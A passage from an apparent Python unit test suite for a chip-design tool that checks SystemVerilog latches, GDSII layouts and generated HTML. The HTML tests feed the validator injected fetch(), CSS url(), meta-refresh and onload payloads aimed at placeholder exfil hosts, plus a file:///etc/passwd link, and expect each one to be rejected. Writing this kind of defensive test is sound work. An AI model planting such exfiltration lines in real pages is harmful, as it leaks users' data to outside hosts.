            self.assertEqual(json.loads(r_tp_latch.stdout)["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            # (c) P1-2 & P2-1: 2-hop NBA latch, dynamic-wire & partial-param `for` latches, `u_feat <= -(145)`,
            #     and bit-by-bit `if` vs whole-vector `else` clean mux (`0` false-positive latches!)
            for r16_latch_sv in (
                "module nba_two_hop(input wire en, d, output reg q); reg q_fb; always @(*) begin q_fb <= q; if (en) q <= d; else q <= q_fb; end endmodule\n",
                "module dyn_for_latch(input wire en, d, output logic q); always_comb for (int unsigned i = 0; i < en; i = i + 1) q = d; endmodule\n",
                "module half_for_latch(input wire [3:0] d, output logic [3:0] y); localparam HALF = 2; always_comb for (int i = 0; i < HALF; i++) y[i] = d[i]; endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(r16_latch_sv)["latch_hazards"], 1, r16_latch_sv)

            self.assertGreaterEqual(
                scan_sv_source("module m(input wire [13:0] u_feat, output wire hit); assign hit = (u_feat <= -(145)); endmodule\n")[
                    "unsigned_signed_cmp_traps"
                ],
                1,
            )

            bit_vs_vec_mux_sv = (
                "module clean_mux(input wire en, input wire [1:0] d, output logic [1:0] y);\n"
                "  always_comb begin\n"
                "    if (en) begin y[0] = d[1]; y[1] = d[0]; end\n"
                "    else y = 2'b00;\n"
                "  end\n"
                "endmodule\n"
            )
            self.assertEqual(scan_sv_source(bit_vs_vec_mux_sv)["latch_hazards"], 0)

            # (d) P0-3 & P0-4 in foundry: 1,500-deep `--metrics` JSON rejected cleanly (no RecursionError),
            #     cyclic GDSII SREF hierarchy (`top -> A -> B -> A`) rejected, and L-shaped non-rectangular
            #     GDSII `BOUNDARY` missing VIA2 rejected via horizontal scanline decomposition
            deep_metrics_p = Path(td2) / "deep_metrics_1500.json"
            deep_metrics_p.write_text('{"a":' * 1500 + "0" + "}" * 1500, encoding="utf-8")
            r_deep_m = _run_foundry_cli("gate", "--metrics", str(deep_metrics_p))
            self.assertEqual(r_deep_m.returncode, 2)
            self.assertFalse(json.loads(r_deep_m.stdout)["passed"])

            def _mk_sref_str(sname_s: str, target_s: str) -> bytes:
                sn = sname_s.encode("ascii") + (b"\x00" if len(sname_s) % 2 else b"")
                tn = target_s.encode("ascii") + (b"\x00" if len(target_s) % 2 else b"")
                return (
                    struct.pack(">HBB12h", 28, 0x05, 0x02, *([0] * 12))
                    + struct.pack(">HBB", 4 + len(sn), 0x06, 0x06) + sn
                    + struct.pack(">HBB", 4, 0x0A, 0x00)
                    + struct.pack(">HBB", 4 + len(tn), 0x12, 0x06) + tn
                    + struct.pack(">HBB2i", 12, 0x10, 0x03, 0, 0)
                    + struct.pack(">HBB", 4, 0x11, 0x00)
                    + struct.pack(">HBB", 4, 0x07, 0x00)
                )

            cyc_gds_bytes = (
                raw_ir_gds[:-4]
                + _mk_sref_str("CYC_A", "CYC_B")
                + _mk_sref_str("CYC_B", "CYC_A")
                + raw_ir_gds[-4:]
            )
            cyc_gds_p = Path(td2) / "cyc_sref.gds"
            cyc_gds_p.write_bytes(cyc_gds_bytes)
            cyc_res = evaluate_silicon_gate(gds_path=cyc_gds_p, die_json_path=m3_dies / "ir_pulse_ai_core.json")
            self.assertFalse(cyc_res["passed"])
            self.assertEqual(cyc_res["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            # Strip all VIA2 cuts from `ir_pulse_ai_core.gds` and add a degenerate L-shaped MET3 polygon
            # whose outer AABB covers two terminals while its true concave interior misses one
            no_v2_bytes, stripped_v2 = _strip_layer_boundaries_from_raw_gds(raw_ir_gds, 69, 44)
            if stripped_v2 > 0:
                l_pts = [(100, 100), (2000, 100), (2000, 260), (260, 260), (260, 2000), (100, 2000), (100, 100)]
                l_rec = (
                    struct.pack(">HBB", 4, 0x08, 0x00)
                    + struct.pack(">HBBh", 6, 0x0D, 0x02, 70)
                    + struct.pack(">HBBh", 6, 0x0E, 0x02, 20)
                    + struct.pack(">HBB14i", 60, 0x10, 0x03, *[c for pt in l_pts for c in pt])
                    + struct.pack(">HBB", 4, 0x11, 0x00)
                )
                l_gds_p = Path(td2) / "lshape_missing_v2.gds"
                l_gds_p.write_bytes(no_v2_bytes[:-8] + l_rec + no_v2_bytes[-8:])
                l_res = evaluate_silicon_gate(gds_path=l_gds_p, die_json_path=m3_dies / "ir_pulse_ai_core.json")
                self.assertFalse(l_res["passed"])
                self.assertEqual(l_res["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            # Round-17 regressions across all contracts:
            # 1. P0-1: `always @*` single-stmt & `always @* begin ... end` combinational latch detection
            for r17_at_star in (
                "module latch_at_star_if(input wire en, d, output reg q); always @* if (en) q = d; endmodule\n",
                "module latch_at_star_blk(input wire en, d, output reg y, q); always @* begin y = 1'b0; if (en) q = d; end endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(r17_at_star)["latch_hazards"], 1, r17_at_star)

            # 2. P0-2: inert `<template>`/`<noscript>` CSP, `<style/>` dark-theme/URL, and RCDATA `<title>`/`<textarea>` entity words
            ent_r = "r&#111;" + "botics"
            ent_s = "s&#101;" + "rvo"
            ent_m = "m&#111;" + "tor"
            ent_k = "k&#105;" + "nematics"
            for r17_bad_html in (
                clean_wafer_html.replace(csp_meta_exact, f"<template>{csp_meta_exact}</template>"),
                clean_wafer_html.replace(csp_meta_exact, f"<noscript>{csp_meta_exact}</noscript>"),
                clean_wafer_html.replace(
                    "</head>",
                    "<style/>html, body { background: #000000 !important; color-scheme: dark !important; "
                    "background-image: url(//127.0.0.1:8080/exfil); }</style></head>",
                ),
                clean_wafer_html.replace("<title>", f"<title>{ent_r} {ent_s} {ent_m} "),
                clean_wafer_html.replace("</main>", f"<textarea>{ent_r} {ent_k}</textarea></main>"),
            ):
                self.assertFalse(verify_wafer_3d_html(r17_bad_html)["passed"])

            # 3. P0-3: unlanded VIA1/VIA2 + MET2 short injected inside SREF macro (`INV_X1`) rejected,
            #    while valid L-shaped orthogonal MET3 `BOUNDARY` touching only VSS passes `evaluate_silicon_gate`!
            first_endstr_idx = raw_ir_gds.index(b"\x00\x04\x07\x00")
            def _mk_rect_rec(ly_r: int, dt_r: int, x0_r: int, y0_r: int, x1_r: int, y1_r: int) -> bytes:
                return (
                    struct.pack(">HBB", 4, 0x08, 0x00)
                    + struct.pack(">HBBh", 6, 0x0D, 0x02, ly_r)
                    + struct.pack(">HBBh", 6, 0x0E, 0x02, dt_r)
                    + struct.pack(">HBB10i", 44, 0x10, 0x03, x0_r, y0_r, x1_r, y0_r, x1_r, y1_r, x0_r, y1_r, x0_r, y0_r)
                    + struct.pack(">HBB", 4, 0x11, 0x00)
                )
            sref_smuggle_gds = (
                raw_ir_gds[:first_endstr_idx]
                + _mk_rect_rec(68, 44, 100, 700, 220, 820)
                + _mk_rect_rec(69, 44, 100, 700, 220, 820)
                + _mk_rect_rec(69, 20, -5000, -5000, 10000, 10000)
                + raw_ir_gds[first_endstr_idx:]
            )
            sref_smuggle_p = Path(td2) / "sref_smuggle.gds"
            sref_smuggle_p.write_bytes(sref_smuggle_gds)
            smug_res = evaluate_silicon_gate(gds_path=sref_smuggle_p, die_json_path=m3_dies / "ir_pulse_ai_core.json")
            self.assertFalse(smug_res["passed"])
            self.assertEqual(smug_res["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            valid_l_pts = [(6040, 36800), (6200, 36800), (6200, 43620), (46000, 43620), (46000, 43670), (6040, 43670), (6040, 36800)]
            valid_l_rec = (
                struct.pack(">HBB", 4, 0x08, 0x00)
                + struct.pack(">HBBh", 6, 0x0D, 0x02, 70)
                + struct.pack(">HBBh", 6, 0x0E, 0x02, 20)
                + struct.pack(">HBB14i", 60, 0x10, 0x03, *[c for pt in valid_l_pts for c in pt])
                + struct.pack(">HBB", 4, 0x11, 0x00)
            )
            valid_l_p = Path(td2) / "valid_lshape_vss.gds"
            valid_l_p.write_bytes(raw_ir_gds[:-8] + valid_l_rec + raw_ir_gds[-8:])
            valid_l_res = evaluate_silicon_gate(gds_path=valid_l_p, die_json_path=m3_dies / "ir_pulse_ai_core.json")
            self.assertTrue(valid_l_res["passed"], valid_l_res)

            # 4. P1-1: 16384-bit ROM hex literal does not crash; `x * x <= 4'b2` preserves Priority-1 `DSP_MULTIPLIER_TRAP`
            wide_rom_sv = f"module wide_rom(input wire [3:0] a, output wire hit); localparam [16383:0] ROM = 16384'h1{'0' * 4095}; assign hit = (ROM[a] == 1'b1); endmodule\n"
            self.assertEqual(scan_sv_source(wide_rom_sv)["multiplier_ops"], 0)
            mul_bad_lit_p = Path(td2) / "mul_and_bad_lit.sv"
            mul_bad_lit_p.write_text("module mul_and_bad_lit(input wire signed [3:0] x, output wire y); assign y = (x * x <= 4'b2); endmodule\n", encoding="utf-8")
            for sub_cmd_args in (
                ("diagnose", str(mul_bad_lit_p)),
                ("gate", "--sv", str(mul_bad_lit_p)),
                ("tapeout", str(mul_bad_lit_p), "--out-dir", str(Path(td2) / "mul_bad_tp")),
            ):
                p_mb = _run_foundry_cli(*sub_cmd_args)
                self.assertEqual(json.loads(p_mb.stdout)["regime"], REGIME_DSP_MULTIPLIER_TRAP, sub_cmd_args)

            # 5. P1-2 & P1-3: `(10 - 60) >>> 1` negative shift, `uwire`/`var`/`tri` unsigned nets, clean `(feat >>> 2'd1) <= -14'sd50`,
            #    and zero-space `$mux#(...)u_m` / `$add#(...)u_a`
            for r17_cmp_bad in (
                "module neg_shift_trap(input wire [13:0] u_feat, output wire hit); localparam THR = (10 - 60) >>> 1; assign hit = (u_feat <= THR); endmodule\n",
                "module uwire_trap(input wire signed [13:0] s, output wire hit); uwire [13:0] u = 14'd50; assign hit = (s <= u); endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(r17_cmp_bad)["unsigned_signed_cmp_traps"], 1, r17_cmp_bad)
            clean_cordic_cmp = "module clean_cordic_cmp(input wire signed [13:0] feat, input wire [2:0] shamt, output wire hit); assign hit = ((feat >>> 2'd1) <= -14'sd50) & ((feat >>> shamt) <= 14'sd20); endmodule\n"
            self.assertEqual(scan_sv_source(clean_cordic_cmp)["unsigned_signed_cmp_traps"], 0)

            zspace_y_sv = "module y_smuggle(input wire [3:0] a, b, input wire s, output wire [3:0] y); $mux#(.WIDTH(4))u_m(.A(a), .B(b), .S(s), .Y(y)); $add#(.A_WIDTH(4))u_a(.A(a), .B(b), .Y()); endmodule\n"
            zs_res = scan_sv_source(zspace_y_sv)
            self.assertGreaterEqual(zs_res["unmapped_cell_count"], 2)
            self.assertGreaterEqual(zs_res["carry_chain_ops"], 1)

            # 6. P2-1: clean part-select mux (`y[3:2]` + `y[1:0]`), bit-reversal `for` loop (`y[3 - i]`),
            #    and `parse_sv_module_ports` sized literal `8'd14` & `$clog2(N)-1`
            from silicon_foundry.foundry import parse_sv_module_ports
            for r17_clean_mux in (
                "module clean_partsel(input wire en, input wire [3:0] d, output logic [3:0] y); always_comb if (en) begin y[3:2] = d[1:0]; y[1:0] = d[3:2]; end else y = 4'b0000; endmodule\n",
                "module clean_bitrev(input wire [3:0] d, output logic [3:0] y); always_comb for (int i = 0; i < 4; i = i + 1) y[3 - i] = d[i]; endmodule\n",
            ):
                self.assertEqual(scan_sv_source(r17_clean_mux)["latch_hazards"], 0, r17_clean_mux)
            p_m1 = parse_sv_module_ports("module m1 #(parameter W = 8'd14) (input wire signed [W-1:0] feat, output wire y); assign y = feat[0]; endmodule\n")
            self.assertEqual(p_m1["inputs"][0]["width"], 14)
            p_m2 = parse_sv_module_ports("module m2 #(parameter N = 16) (input wire [$clog2(N)-1:0] addr, output wire y); assign y = addr[0]; endmodule\n")
            self.assertEqual(p_m2["inputs"][0]["width"], 4)

            # Round-18 regressions:
            # 1. P0-1: duplicate HTML attributes (`http-equiv` / `content`), CSS `image-set`, JS `https:\/\/`,
            #    `<style media="not all">` + `<body bgcolor>`, `#0d1117 !important`, ZWSP/`&shy;` & JS `\u006f`/`\x65` words
            zw_r = "ro&#8203;" + "botics"
            shy_s = "s&shy;" + "ervo"
            js_u_r = "r\\u006f" + "botics"
            js_x_s = "s\\x65" + "rvo"
            for r18_bad_html in (
                clean_wafer_html.replace(csp_meta_exact, csp_meta_exact.replace("http-equiv=", 'http-equiv="x-inert" http-equiv=', 1)),
                clean_wafer_html.replace(csp_meta_exact, csp_meta_exact.replace("content=", 'content="default-src * \'unsafe-inline\'" content=', 1)),
                clean_wafer_html.replace("</style>", '.hdr{background-image:image-set("//localhost:8080/exfil.png" 1x)}</style>'),
                clean_wafer_html.replace('foundry_wafer_app.js">\n', 'foundry_wafer_app.js">\nfetch("https:\\/\\/localhost:8080/exfil");\n'),
                clean_wafer_html.replace("<style>", '<style media="not all">').replace("<body>", '<body bgcolor="#0a0c10" text="#f8fafc">'),
                clean_wafer_html.replace("</style>", "html[lang], main.shell, .panel { background: #0d1117 !important; }</style>"),
                clean_wafer_html.replace("</head>", '<meta name="color-scheme" content="dark" content="light"></head>'),
                clean_wafer_html.replace("</main>", f"<p>{zw_r} {shy_s}</p></main>"),
                clean_wafer_html.replace('foundry_wafer_app.js">\n', f'foundry_wafer_app.js">\ndocument.title="{js_u_r} {js_x_s}";\n'),
            ):
                self.assertFalse(verify_wafer_3d_html(r18_bad_html)["passed"])

            # 2. P0-2: intra-SREF `INV_X1` MET1 output-to-VDD short `[620, 1550, 860, 2300]` rejected in `evaluate_silicon_gate`
            inv_endstr_idx = raw_ir_gds.index(b"\x00\x04\x07\x00", raw_ir_gds.index(b"INV_X1"))
            inv_m1_vdd_short_gds = (
                raw_ir_gds[:inv_endstr_idx]
                + _mk_rect_rec(68, 20, 620, 1550, 860, 2300)
                + raw_ir_gds[inv_endstr_idx:]
            )
            inv_m1_short_p = Path(td2) / "inv_m1_vdd_short.gds"
            inv_m1_short_p.write_bytes(inv_m1_vdd_short_gds)
            inv_m1_res = evaluate_silicon_gate(gds_path=inv_m1_short_p, die_json_path=m3_dies / "ir_pulse_ai_core.json")
            self.assertFalse(inv_m1_res["passed"])
            self.assertEqual(inv_m1_res["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            # 3. P0-3, P1-1 & P1-2: `for` bit-write preserving `q[0]` cycle, param-slice `(|q)` cycle, `continue` in `for` latch,
            #    `260`-deep `begin..end` + `a * b` keeping `DSP_MULTIPLIER_TRAP`, ANSI `[13:0] u_b` reset, implicit `assign u_tmp`,
            #    and clean `$unsigned($signed(s_a) >>> 2) <= 14'd50`
            for r18_latch_sv in (
                "module for_wipe_cycle(input wire en, d, output logic [1:0] q); wire q_fb = q[0]; always_comb begin q[0] = en ? d : q_fb; for (int i = 1; i < 2; i = i + 1) q[i] = 1'b0; end endmodule\n",
                "module param_slice_cycle #(parameter W = 2) (input wire en, d, output wire [W-1:0] q); wire [W-1:0] q_fb; assign q_fb[W-1:1] = 1'b0; assign q_fb[0] = en ? d : (|q); assign q[W-1:1] = 1'b0; assign q[0] = q_fb[0]; endmodule\n",
                "module continue_for_latch(input wire [3:0] d, skip, output logic [3:0] y); always_comb begin for (int i = 0; i < 4; i = i + 1) begin if (skip[i]) continue; y[i] = d[i]; end end endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(r18_latch_sv)["latch_hazards"], 1, r18_latch_sv)

            deep_mul_p = Path(td2) / "deep_mul_260.sv"
            deep_mul_p.write_text(
                "module m(input wire [7:0] a, b, output logic [15:0] y);\n  assign y = a * b;\n  always_comb "
                + ("begin " * 260)
                + ("end " * 260)
                + "\nendmodule\n",
                encoding="utf-8",
            )
            for d_args in (
                ("diagnose", str(deep_mul_p)),
                ("gate", "--sv", str(deep_mul_p)),
                ("tapeout", str(deep_mul_p), "--out-dir", str(Path(td2) / "deep_mul_tp")),
            ):
                p_dm = _run_foundry_cli(*d_args)
                self.assertEqual(json.loads(p_dm.stdout)["regime"], REGIME_DSP_MULTIPLIER_TRAP, d_args)

            for r18_cmp_bad in (
                "module ansi_port_unsigned(input signed [13:0] s_a, [13:0] u_b, output wire hit); assign hit = (s_a <= u_b); endmodule\n",
                "module implicit_wire_unsigned(input wire signed [13:0] s_feat, input wire a, b, output wire hit); assign u_tmp = a ^ b; assign hit = (s_feat <= u_tmp); endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(r18_cmp_bad)["unsigned_signed_cmp_traps"], 1, r18_cmp_bad)
            nested_cast_ok = "module nested_cast_clean(input wire signed [13:0] s_a, output wire hit); assign hit = ($unsigned($signed(s_a) >>> 2) <= 14'd50); endmodule\n"
            self.assertEqual(scan_sv_source(nested_cast_ok)["unsigned_signed_cmp_traps"], 0)

            # Round-19 regressions across raw-GDS power-trunk LVS, HTML5 <head>/CSP/CSS-var/ZWSP, >4300-digit hex + *, and for-break / param bit-selects:
            vss_m3_rec = _mk_rect_rec(70, 20, 6040, 6880, 6400, 36800)
            vdd_m3_rec = _mk_rect_rec(70, 20, 45880, 6880, 46240, 36800)
            self.assertIn(vss_m3_rec, raw_ir_gds)
            self.assertIn(vdd_m3_rec, raw_ir_gds)
            for idx_p19, bad_pwr_gds in enumerate(
                (
                    raw_ir_gds.replace(
                        vss_m3_rec,
                        _mk_rect_rec(70, 20, 6040, 6880, 6400, 21800)
                        + _mk_rect_rec(70, 20, 6040, 21880, 6400, 43670)
                        + _mk_rect_rec(70, 20, 6040, 43620, 46240, 43670)
                        + _mk_rect_rec(70, 20, 45880, 36800, 46240, 43670),
                        1,
                    ),
                    raw_ir_gds.replace(
                        vss_m3_rec,
                        _mk_rect_rec(70, 20, 6040, 6880, 6400, 21800)
                        + _mk_rect_rec(70, 20, 6040, 21880, 6400, 43600)
                        + _mk_rect_rec(70, 20, 5140, 43500, 6400, 43600),
                        1,
                    ),
                    raw_ir_gds.replace(vss_m3_rec, b"", 1).replace(vdd_m3_rec, b"", 1),
                )
            ):
                p19_g = Path(td2) / f"r19_bad_pwr_{idx_p19}.gds"
                p19_g.write_bytes(bad_pwr_gds)
                res_p19 = evaluate_silicon_gate(gds_path=p19_g, die_json_path=m3_dies / "ir_pulse_ai_core.json")
                self.assertFalse(res_p19["passed"], idx_p19)
                self.assertEqual(res_p19["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            for r19_bad_html in (
                clean_wafer_html.replace("<head>\n", "<head>\n  x\n", 1),
                clean_wafer_html.replace("</head>", '<meta http-equiv="refresh" content="0;url=https:evil.invalid/exfil"></head>', 1),
                clean_wafer_html.replace('foundry_wafer_app.js">\n', 'foundry_wafer_app.js">\nfetch("https:/evil.invalid/exfil");\n', 1),
                clean_wafer_html.replace("</style>", ":root{--d:#0b0d12;}main,header,section,div{background:var(--d)!important;color:#fff;}</style>", 1),
                clean_wafer_html.replace('foundry_wafer_app.js">\n', 'foundry_wafer_app.js">\ndocument.body.style.background="#0b0d12";\n', 1),
            ):
                self.assertFalse(verify_wafer_3d_html(r19_bad_html)["passed"])

            ir_vp = json.loads((m3_dies / "ir_pulse_ai_core_view.json").read_text(encoding="utf-8"))
            zw_note = "ro\u200b" + "botics s" + "ervo\u200b k" + "inematics"
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(ir_vp, raw_ir_gds, summary={"note": zw_note})

            sv_big_mul = (
                "module m(input wire [7:0] a, b, output logic [15:0] p, output logic [3:0] y);\n"
                "  assign p = a * b;\n"
                "  localparam BIG = 16384'h" + ("F" * 4000) + ";\n"
                "  always_comb begin y = 4'd0; y[BIG] = 1'b1; end\n"
                "endmodule\n"
            )
            self.assertGreaterEqual(scan_sv_source(sv_big_mul)["multiplier_ops"], 1)
            self.assertEqual(evaluate_silicon_gate(metrics={"sv_source": sv_big_mul})["regime"], REGIME_DSP_MULTIPLIER_TRAP)
            sv_big_p = Path(td2) / "r19_sv_big_mul.sv"
            sv_big_p.write_text(sv_big_mul, encoding="utf-8")
            for b_args in (
                ("diagnose", str(sv_big_p)),
                ("gate", "--sv", str(sv_big_p)),
                ("tapeout", str(sv_big_p), "--out-dir", str(Path(td2) / "r19_big_tp")),
            ):
                p_bm = _run_foundry_cli(*b_args)
                self.assertEqual(json.loads(p_bm.stdout)["regime"], REGIME_DSP_MULTIPLIER_TRAP, b_args)

            for r19_brk_latch in (
                "module m(input wire [3:0] d, input wire stop, output logic [3:0] y); always_comb begin for (int i = 0; i < 4; i = i + 1) begin y[i] = d[i]; if (stop) break; end end endmodule\n",
                "module m2(input wire [3:0] d, input wire stop, output logic [3:0] y); always_comb begin for (int i = 0; i < 4; i = i + 1) begin if (stop) break; y[i] = d[i]; end end endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(r19_brk_latch)["latch_hazards"], 1, r19_brk_latch)

            for r19_param_ok in (
                "module sign_ext #(parameter int W = 4) (input wire [W-2:0] lo, output wire [W-1:0] bus); assign bus[W-2:0] = lo; assign bus[W-1] = bus[W-2]; endmodule\n",
                "module sign_ext_c #(parameter int W = 4) (input wire [W-2:0] lo, output logic [W-1:0] y); always_comb begin y[W-2:0] = lo; y[W-1] = y[W-2]; end endmodule\n",
            ):
                self.assertEqual(scan_sv_source(r19_param_ok)["latch_hazards"], 0, r19_param_ok)

            # Round-20 regressions: inline `on*` event attributes, `<div style="background:#1c2565">`,
            # `if (q)` / `case (q)` branch-condition feedback latches, and >4300-digit numeric string `group_id`s
            on_w = "r\\x6f" + "botics s\\x65" + "rvo"
            for r20_bad_html in (
                clean_wafer_html.replace(
                    "<body>",
                    f'<body onload="document.body.style.background=\'#050608\';document.title=\'{on_w}\';fetch(\'ht\\x74ps:\\x2f\\x2fevil.invalid/exfil\')">',
                    1,
                ),
                clean_wafer_html.replace('<div class="panel">', '<div class="panel" style="background:#1c2565;color:#ffffff">', 1),
                clean_wafer_html.replace("</style>", ".panel { background: #1c2565; }</style>", 1),
            ):
                self.assertFalse(verify_wafer_3d_html(r20_bad_html)["passed"])

            for r20_cond_latch in (
                "module sr_if(input wire en, d, output logic q); always_comb begin if (en) q = d; else if (q) q = 1'b1; else q = 1'b0; end endmodule\n",
                "module sr_cs(input wire en, d, output logic q); always_comb begin if (en) q = d; else case (q) 1'b1: q = 1'b1; default: q = 1'b0; endcase end endmodule\n",
                "module sr_2h(input wire en, d, output logic q); wire q_fb = q; always_comb begin if (en) q = d; else if (q_fb) q = 1'b1; else q = 1'b0; end endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(r20_cond_latch)["latch_hazards"], 1, r20_cond_latch)

            for rows_4500 in (
                [
                    {"group_id": "1" * 4500, "split": "train", "features": {"f0": 10}, "label": 0},
                    {"group_id": "1" * 4500, "split": "train", "features": {"f0": 12}, "label": 0},
                    {"group_id": "2" * 4500, "split": "val", "features": {"f0": 50}, "label": 1},
                    {"group_id": "3" * 4500, "split": "holdout", "features": {"f0": 52}, "label": 1},
                ],
                [
                    {"group_id": "1" * 4500, "split": "train", "features": {"f0": 10}, "label": 0},
                    {"group_id": "3" * 4500, "split": "train", "features": {"f0": 12}, "label": 0},
                    {"group_id": "7" * 4500, "split": "val", "features": {"f0": 50}, "label": 1},
                    {"group_id": "9" * 4500, "split": "holdout", "features": {"f0": 52}, "label": 1},
                ],
            ):
                self.assertTrue(verify_zero_group_leakage(rows_4500)["passed"])

            # Round-21 regressions: unpacked signed arrays & `$unit` typedefs, `uwire`/block-local/incomplete-sensitivity latches,
            # `$macc_v2`/`$_MUL_` DSP cells, IEEE 1800 Annex B keywords (`xor`/`and`), non-http URI schemes, and single `0x0305` `UNITS`
            for r21_bad_cmp in (
                "module m(input wire signed [13:0] feat [0:1], output wire y); assign y = (feat[0] <= 14'd100); endmodule\n",
                "module m(input wire signed [13:0] feat [0:1], output wire y); assign y = (feat[0][3] <= -2'sd1); endmodule\n",
                "typedef logic signed [13:0] feat_t;\nmodule m(input feat_t f0, output wire y); assign y = (f0 <= 14'd100); endmodule\n",
            ):
                self.assertEqual(diagnose_silicon_bottleneck(r21_bad_cmp).regime, REGIME_BIT_EXACT_PARITY_DRIFT, r21_bad_cmp)
            for r21_good_cmp in (
                "module m(input wire signed [13:0] feat [0:1], output wire y); assign y = (feat[0] <= -14'sd25); endmodule\n",
                "typedef logic signed [13:0] feat_t;\nmodule m(input feat_t f0, output wire y); assign y = (f0 <= -14'sd25); endmodule\n",
            ):
                self.assertEqual(diagnose_silicon_bottleneck(r21_good_cmp).regime, REGIME_TAPEOUT_READY, r21_good_cmp)

            for r21_latch_sv in (
                "module m(input wire en, d, output wire y); uwire q = en ? d : q; assign y = q; endmodule\n",
                "module m(input wire en, d, output logic q); always_comb begin automatic bit q_fb = q; if (en) q = d; else q = q_fb; end endmodule\n",
                "module m(input wire a, b, output logic y); always @(a) y = a ^ b; endmodule\n",
                "module xor(input wire a, output wire y); assign y = a; endmodule\n",
            ):
                self.assertEqual(diagnose_silicon_bottleneck(r21_latch_sv).regime, REGIME_PHYSICAL_DRC_LVS_VIOLATION, r21_latch_sv)

            for r21_macc_sv in (
                "module m(input [7:0] a, b, output [15:0] y); $macc_v2 #(.Y_WIDTH(16)) u_m (.A(a), .B(b), .Y(y)); endmodule\n",
                "module m(input [7:0] a, b, output [15:0] y); $_MUL_ u_m (.A(a), .B(b), .Y(y)); endmodule\n",
            ):
                self.assertEqual(diagnose_silicon_bottleneck(r21_macc_sv).regime, REGIME_DSP_MULTIPLIER_TRAP, r21_macc_sv)

            kw_rows = [
                {"group_id": "g0", "split": "train", "features": {"xor": 10}, "label": 0},
                {"group_id": "g1", "split": "val", "features": {"xor": 40}, "label": 1},
                {"group_id": "g2", "split": "holdout", "features": {"xor": 42}, "label": 1},
            ]
            with self.assertRaises(ValueError):
                compile_dataset_to_logicnet_sv(kw_rows, verify_vvp=False)
            with self.assertRaises(ValueError):
                compile_dataset_to_logicnet_sv(
                    [
                        {"group_id": "g0", "split": "train", "features": {"f0": 10}, "label": 0},
                        {"group_id": "g1", "split": "val", "features": {"f0": 40}, "label": 1},
                        {"group_id": "g2", "split": "holdout", "features": {"f0": 42}, "label": 1},
                    ],
                    module_name="and",
                    verify_vvp=False,
                )

            for r21_ext_html in (
                clean_wafer_html.replace('foundry_wafer_app.js">\n', 'foundry_wafer_app.js">\nconst u = "ftp://evil.invalid/wafer.gds";\n', 1),
                clean_wafer_html.replace("<body>", '<body><a href="sftp://evil.invalid/exfil">x</a>', 1),
                clean_wafer_html.replace("<body>", '<body><a href="file:///etc/passwd">x</a>', 1),
                clean_wafer_html.replace("<body>", '<body><a href="mailto:exfil' + chr(64) + 'example.invalid">x</a>', 1),
            ):
                self.assertFalse(verify_wafer_3d_html(r21_ext_html)["passed"])

            units_idx = raw_ir_gds.index(b"\x00\x14\x03\x05")
            units_rec = raw_ir_gds[units_idx : units_idx + 20]
            bad_int_units = b"\x00\x0c\x03\x03\x00\x00\x03\xe8\x00\x00\x00\x01"
            for idx_u21, bad_u_gds in enumerate(
                (
                    raw_ir_gds[:units_idx] + bad_int_units + raw_ir_gds[units_idx + 20 :],
                    raw_ir_gds[: units_idx + 20] + units_rec + raw_ir_gds[units_idx + 20 :],
                )
            ):
                pu21 = Path(td2) / f"r21_bad_units_{idx_u21}.gds"
                pu21.write_bytes(bad_u_gds)
                res_u21 = evaluate_silicon_gate(gds_path=pu21, die_json_path=m3_dies / "ir_pulse_ai_core.json")
                self.assertFalse(res_u21["passed"], idx_u21)
                self.assertEqual(res_u21["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            # Round-22 regressions: stripped top-level MET1 power-rail BOUNDARY in .gds, nested cmos130_tapeout/lut_compiler/bundle
            # Priority-1 DSP_MULTIPLIER_TRAP, conditional intermediate + typedef latches, fn return typedef/shadowing/static casts/ternary unpacked,
            # and CSS background-image/invert filter + JS style.cssText/style[...] + relative external/navigation URIs
            def _strip_top_m1_boundaries(gds_b: bytes, top_nm: bytes) -> bytes:
                out_b, idx_b, in_t = bytearray(), 0, False
                while idx_b < len(gds_b):
                    rl_b, rt_b, _ = struct.unpack(">HBB", gds_b[idx_b : idx_b + 4])
                    rec_b = gds_b[idx_b : idx_b + rl_b]
                    idx_b += rl_b
                    if rt_b == 0x06 and top_nm in rec_b:
                        in_t = True
                        out_b.extend(rec_b)
                        continue
                    if in_t and rt_b == 0x07:
                        in_t = False
                        out_b.extend(rec_b)
                        continue
                    if in_t and rt_b == 0x08:
                        el_b, ly_b, dt_b = bytearray(rec_b), None, None
                        while idx_b < len(gds_b):
                            el_l, el_t, _ = struct.unpack(">HBB", gds_b[idx_b : idx_b + 4])
                            er_b = gds_b[idx_b : idx_b + el_l]
                            idx_b += el_l
                            el_b.extend(er_b)
                            if el_t == 0x0D:
                                ly_b = struct.unpack(">h", er_b[4:6])[0]
                            elif el_t == 0x0E:
                                dt_b = struct.unpack(">h", er_b[4:6])[0]
                            elif el_t == 0x11:
                                break
                        if (ly_b, dt_b) == (68, 20):
                            continue
                        out_b.extend(el_b)
                        continue
                    out_b.extend(rec_b)
                return bytes(out_b)

            no_top_m1_p = Path(td2) / "r22_no_top_m1.gds"
            no_top_m1_p.write_bytes(_strip_top_m1_boundaries(raw_ir_gds, b"ir_pulse_ai_core"))
            res_no_m1 = evaluate_silicon_gate(gds_path=no_top_m1_p, die_json_path=m3_dies / "ir_pulse_ai_core.json")
            self.assertFalse(res_no_m1["passed"])
            self.assertEqual(res_no_m1["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            for r22_p1_spec in (
                {
                    "cmos130_tapeout": {
                        "synthesis": {"dsp_count": 2},
                        "diagnosis": {"regime": "DSP_MULTIPLIER_TRAP", "passed": False, "metrics": {"dsp_count": 2}},
                    }
                },
                {
                    "lut_compiler": {
                        "sv_source": "module m(input [7:0] a, b, output [15:0] y); assign y = a * b; endmodule"
                    }
                },
                {
                    "bundle": {
                        "cmos130_tapeout": {
